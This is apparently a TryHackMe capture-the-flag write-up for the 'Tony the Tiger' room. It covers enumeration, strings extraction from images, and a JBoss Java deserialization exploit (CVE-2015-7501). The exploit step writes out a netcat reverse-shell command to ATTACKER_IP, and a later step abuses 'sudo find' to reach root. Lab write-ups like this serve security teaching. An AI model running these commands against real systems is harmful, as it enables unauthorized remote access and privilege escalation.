# TryHackMe - Tony the Tiger

* **Platform:** TryHackMe
* **Room:** Tony the Tiger
* **Difficulty:** Easy
* **Tools Used:** Nmap, Gobuster, Strings, Python, Netcat, SSH

## TL;DR Summary

```text
Port and Service Enumeration
        ↓
Tony's Blog and Image Enumeration
        ↓
Hidden Data Extraction with Strings
        ↓
JBoss Java Deserialization (CVE-2015-7501)
        ↓
Reverse Shell
        ↓
SSH as jboss
        ↓
Sudo Find Abuse
        ↓
Root
```

## Enumeration

I started with a full TCP scan to identify all exposed services.

```bash
export ip=10.10.10.10

nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 6.6.1p1 Ubuntu
80/tcp   open  http        Apache httpd 2.4.7
1090/tcp open  java-rmi    Java RMI
1091/tcp open  java-rmi    Java RMI
1098/tcp open  java-rmi    Java RMI
1099/tcp open  java-object Java Object Serialization
4446/tcp open  java-object Java Object Serialization
5500/tcp open  hotline
8009/tcp open  ajp13       Apache Jserv
8080/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
8083/tcp open  http        JBoss service
```

Port 80 hosted Tony's blog, while port 8080 exposed a JBoss application server.

```bash
curl -i http://$ip/
curl -i http://$ip/robots.txt
curl -i http://$ip:8080/

HTTP/1.1 200 OK
Server: Apache/2.4.7
Content-Type: text/html

HTTP/1.1 200 OK
Server: Apache-Coyote/1.1
Content-Type: text/html
```

I also checked the common web directories.

```bash
gobuster dir -u http://$ip -w /usr/share/wordlists/dirb/common.txt

/blog                 (Status: 200)
/robots.txt           (Status: 200)
/images               (Status: 200)
```

## Analysis

### Java Serialization and Deserialization

Serialization converts an object's state into a representation that can be stored or transmitted. Deserialization reconstructs that state. Processing untrusted serialized objects can violate an application's security assumptions; the lab demonstrates the consequences of insecure deserialization.

The blog contained a post with images. One of the images appeared to contain hidden data, so I downloaded the available images and inspected them with `strings`.

```bash
wget http://$ip/images/tony.jpg -O tony.jpg
wget http://$ip/images/tony2.jpg -O tony2.jpg

strings tony.jpg | tee tony_strings.txt
strings tony2.jpg | tee tony2_strings.txt

[image metadata]
[embedded text]
********************************
```

The extracted value was the room's first flag. I kept it masked in this writeup.

The JBoss service on port 8080 was the main attack surface. The room material described a Java deserialization vulnerability affecting JBoss and the Apache Commons Collections library.

```bash
nmap -Pn -p 8080 --script http-title,http-methods $ip

8080/tcp open  http
| http-title: Welcome to JBoss AS
| http-methods:
|   Supported Methods: GET HEAD POST PUT DELETE TRACE OPTIONS
```

## Exploitation

### CVE-2015-7501 Java Deserialization

I used the exploit files supplied by the room. The exploit generates a serialized Java payload with `ysoserial.jar` and sends it to the JBoss invoker endpoint.

First, I started a listener on my attacking machine.

```bash
nc -lvnp 4444

listening on [any] 4444 ...
```

I then ran the provided exploit and supplied a reverse-shell command. The address in the command is my attacking machine, not the target.

```bash
cd jboss
python2 exploit.py $ip:8080 'nc -e /bin/sh ATTACKER_IP 4444'

[*] Target IP: 10.10.10.10
[*] Target PORT: 8080
[+] Command executed successfully
```

The listener returned a shell from the JBoss process.

```bash
whoami
cmnatic

id
uid=1000(cmnatic) gid=1000(cmnatic) groups=1000(cmnatic)
```

I upgraded the shell before continuing with local enumeration.

```bash
python -c 'import pty; pty.spawn("/bin/bash")'

cmnatic@tonythetiger:/$
```

## Privilege Escalation

### Accessing the JBoss Account

I enumerated local users and checked the JBoss home directory.

```bash
cat /etc/passwd | grep -E 'cmnatic|jboss'

cmnatic:x:1000:1000::/home/cmnatic:/bin/bash
jboss:x:1001:1001::/home/jboss:/bin/bash

ls -la /home/jboss

-rw-r--r-- 1 jboss jboss  128 .jboss.txt
-rw-r--r-- 1 jboss jboss  210 note
```

The hidden file contained the JBoss user flag.

```bash
cat /home/jboss/.jboss.txt
********************************
```

The note contained a password. I masked it instead of publishing the real value.

```bash
cat /home/jboss/note
The password for the jboss account is:
****************
```

I switched to the JBoss account using the recovered credential.

```bash
su - jboss
Password: ****************

whoami
jboss

id
uid=1001(jboss) gid=1001(jboss) groups=1001(jboss)
```

### Sudo Permission Abuse

I checked the commands available to the JBoss account through sudo.

```bash
sudo -l

User jboss may run the following commands on tonythetiger:
    (root) NOPASSWD: /usr/bin/find
```

The `find` binary can execute another command with its `-exec` option. Since it can be executed as root, I used it to start a root shell.

```bash
sudo find . -exec /bin/sh \; -quit

# whoami
root

# id
uid=0(root) gid=0(root) groups=0(root)
```

I read the root flag and left its value masked.

```bash
cat /root/root.txt
********************************
```

Tony's flag, the JBoss user flag and the final flag are documented with values masked. The demonstration files were supplied by the room; credit belongs to their original authors.

## What We Learned

* A full port scan can reveal Java RMI, JBoss, and AJP services that a default scan may miss.
* Public blog images should be checked for embedded metadata or readable strings.
* Java deserialization vulnerabilities can result in command execution under the application account.
* JBoss management and invoker endpoints must not be exposed without authentication and network controls.
* Local enumeration should include hidden files in other users' home directories when permissions allow it.
* Sudo permissions for powerful binaries such as `find` can provide a direct privilege-escalation path.
